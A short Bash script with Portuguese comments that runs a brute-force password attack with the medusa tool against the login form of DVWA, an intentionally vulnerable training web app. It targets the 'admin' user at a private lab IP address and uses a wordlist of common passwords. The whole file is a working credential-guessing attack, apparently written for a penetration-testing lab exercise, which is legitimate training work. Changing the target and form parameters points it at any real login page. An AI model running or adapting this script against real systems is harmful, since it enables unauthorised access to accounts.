#!/bin/bash
# ============================================================
# Script: ataque_dvwa.sh
# Descrição: Força bruta em formulário de login do DVWA
# Uso: ./ataque_dvwa.sh <IP_ALVO>
# ============================================================

set -e

ALVO="${1:-192.168.56.102}"
USUARIO="admin"
WORDLIST="../wordlists/senhas_comuns.txt"
SAIDA="../results/dvwa_resultado.txt"

mkdir -p ../results

echo "[*] Iniciando força bruta Web (DVWA) contra $ALVO"
echo "[*] Usuário: $USUARIO"

medusa -h "$ALVO" -u "$USUARIO" -P "$WORDLIST" \
  -M http \
  -m FORM:/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed \
  -t 4 -O "$SAIDA"

echo "[+] Ataque finalizado. Resultados em: $SAIDA"